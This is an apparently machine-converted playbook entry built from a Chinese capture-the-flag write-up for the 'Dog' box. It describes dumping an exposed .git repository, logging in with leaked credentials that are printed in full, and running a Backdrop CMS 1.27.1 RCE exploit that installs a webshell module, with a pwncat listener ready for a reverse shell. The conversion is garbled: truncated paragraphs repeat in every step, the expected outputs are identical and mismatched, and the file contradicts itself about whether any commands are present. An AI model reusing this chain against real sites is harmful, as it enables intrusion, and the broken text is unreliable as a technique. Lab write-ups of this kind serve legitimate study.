---
id: challenge-dog-8b2afb
name: Dog
description: 尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kali)-[~/tmp] └─$ tar czf shell.tar shell └─$ pwncat-cs -lp 9999 [15:19:44] Welcome to pwncat 🐈! [15:21
category: misc
triggers: [dog, general, ctf 11]
tools: [nmap, python, file, git]
artifacts: [.zip, .tar]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-5bdd47c56ee9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Dog

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-5bdd47c56ee9.json` (`TECH-225D31AD140410CA`)
**Source validation:** `imported`

## When to use

- Dog
- general
- CTF 11

## Steps

### 1. Port 80 Web Service

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kal

**Expected:** ┌──(randark ㉿ kali)-[~/tmp] └─$ perl ~/tools/dvcs-ripper-master/rip-git.pl -v -u http://{target_ip}/.git/ [i] Downloading git files from http://{target_ip}/.git/ [i] Auto-detecting 404 as 200 with 3 requests [i] Getting correct 404 responses [i] Using session name: KELTxFzt [d] found COMMIT_EDITMSG [d] found config [d] found description [d] found HEAD [d] found index [!] Not found for packed-refs: 404 Not Found [!] Not found for objects/info/alternates: 404 Not Found [!] Not found for info/graft

### 2. Port 80 Web Service (command 2)

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kal Documented artifact: 在网站的用户登录界面 `http://{target_ip}/?q=user/login` 成功使用凭据 `tiffany@dog.htb:BackDropJ2024DS2024` 进行登录 在 `http://{target_ip}/?q=admin/modules/install` 中，找到了模块的安装功能点 参考 [Backdrop CMS 1.27.1 - Authenticated Remote Command Execution (RCE)](https://www.exploit-db.com/exploits/52021) 需要打包一个包含有恶意模块的 tar 包，而不是 zip 包，因为 CMS 暂未添加有 zip 模块

**Expected:** ┌──(randark ㉿ kali)-[~/tmp] └─$ perl ~/tools/dvcs-ripper-master/rip-git.pl -v -u http://{target_ip}/.git/ [i] Downloading git files from http://{target_ip}/.git/ [i] Auto-detecting 404 as 200 with 3 requests [i] Getting correct 404 responses [i] Using session name: KELTxFzt [d] found COMMIT_EDITMSG [d] found config [d] found description [d] found HEAD [d] found index [!] Not found for packed-refs: 404 Not Found [!] Not found for objects/info/alternates: 404 Not Found [!] Not found for info/graft

### 3. Port 80 Web Service (command 3)

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kal Documented artifact: 然后上传打包好的 tar 包 而后在 `http://{target_ip}/modules/shell/` 就可以发现上传好的恶意模块 尝试进行利用 利用成功，考虑反弹 shell ## 反弹 shell 使用 webshell 执行以下命令

**Expected:** ┌──(randark ㉿ kali)-[~/tmp] └─$ perl ~/tools/dvcs-ripper-master/rip-git.pl -v -u http://{target_ip}/.git/ [i] Downloading git files from http://{target_ip}/.git/ [i] Auto-detecting 404 as 200 with 3 requests [i] Getting correct 404 responses [i] Using session name: KELTxFzt [d] found COMMIT_EDITMSG [d] found config [d] found description [d] found HEAD [d] found index [!] Not found for packed-refs: 404 Not Found [!] Not found for objects/info/alternates: 404 Not Found [!] Not found for info/graft

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
